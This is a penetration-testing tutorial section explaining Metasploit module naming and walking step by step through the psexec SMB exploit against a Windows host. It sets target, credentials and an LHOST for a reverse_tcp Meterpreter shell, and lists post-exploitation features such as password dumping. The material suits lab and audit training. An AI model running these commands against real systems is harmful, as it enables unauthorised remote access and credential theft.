## Section 7: Automating Payloads & Delivery with Metasploit

### 1. What is Metasploit?
* **Metasploit** is a free, all-in-one hacking framework (made by Rapid7) that automates finding weaknesses, sending payloads, and getting a shell on a target computer.
* Instead of typing long manual commands every time, Metasploit gives you ready-made **modules** where you just fill in the IP addresses and click run.
* **Important Rule:** Never run a Metasploit module blindly without knowing what it does—in a real company audit, the wrong module can crash a live server.

---

### 2. Understanding a Module Name (`exploit/windows/smb/psexec`)
When you search inside Metasploit, every module name is like a folder path that tells you exactly what it does:

| Part | Meaning (In Simple Words) |
| :--- | :--- |
| **`exploit/`** | **Type of tool:** This module attacks a weakness to give you a shell (other types are `auxiliary/` for scanning and `post/` for after-hack tasks). |
| **`windows/`** | **Target OS:** Built for Windows computers. |
| **`smb/`** | **Target Service:** Attacks the SMB file-sharing service (Port `445`). |
| **`psexec`** | **Method:** Uses a valid Admin username & password to upload a small service and give you remote access. |

---

### 3. Step-by-Step Metasploit Workflow (Example: Windows SMB)

#### Step 1: Scan the Target First (Nmap)
Before opening Metasploit, always scan the target to see which OS and ports are open:
```bash
nmap -sC -sV -Pn <TARGET_IP>
```
*(Example: We see Port `445` SMB open on a Windows machine).*

#### Step 2: Start Metasploit Console
Open your Kali terminal and launch Metasploit as root:
```bash
sudo msfconsole
```

#### Step 3: Search and Select a Module
Search for modules matching the open service (`smb`), then pick one using its name or number:
```bash
msf6 > search smb
msf6 > use exploit/windows/smb/psexec
```
*(Note: The search list numbers can change after updates, so using the full module name is the safest habit).*

#### Step 4: Check and Set Required Options
View what information the module needs, then fill in your target details:
```bash
msf6 exploit(windows/smb/psexec) > options
msf6 exploit(windows/smb/psexec) > set RHOSTS <TARGET_IP>
msf6 exploit(windows/smb/psexec) > set SHARE ADMIN$
msf6 exploit(windows/smb/psexec) > set SMBUser <USERNAME>
msf6 exploit(windows/smb/psexec) > set SMBPass <PASSWORD>
msf6 exploit(windows/smb/psexec) > set LHOST <YOUR_KALI_TUN0_IP>
```
* **`RHOSTS`** = Remote Host (Victim's IP address).
* **`LHOST`** = Local Host (Your Kali `tun0` VPN IP address).
* **`LPORT`** = Local Port on your Kali machine waiting for the shell (default is `4444`).
* **`SHARE`** = `ADMIN$` (Default hidden Windows admin folder used to upload the payload).

#### Step 5: Launch the Attack
Run the exploit (you can type either `exploit` or `run`):
```bash
msf6 exploit(windows/smb/psexec) > exploit
```
Metasploit automatically starts a listener, logs into the target, sends the payload, and opens a session!

---

### 4. Meterpreter vs. Normal System Shell (`shell`)
* **What is Meterpreter (`meterpreter >`)?**
  * It is Metasploit's default, super-powered payload (`windows/meterpreter/reverse_tcp`).
  * It runs completely inside the computer's **RAM (memory)** using DLL injection—meaning it does not save noisy `.exe` files on the hard drive.
  * Type `?` inside `meterpreter >` to see built-in commands (upload/download files, take screenshots, dump passwords, check processes).
* **Switching to Normal Windows CMD (`C:\WINDOWS\system32>`):**
  * Meterpreter does not run normal Windows commands directly. To drop into a real Windows Command Prompt, just type:
    ```text
    meterpreter > shell
    ```
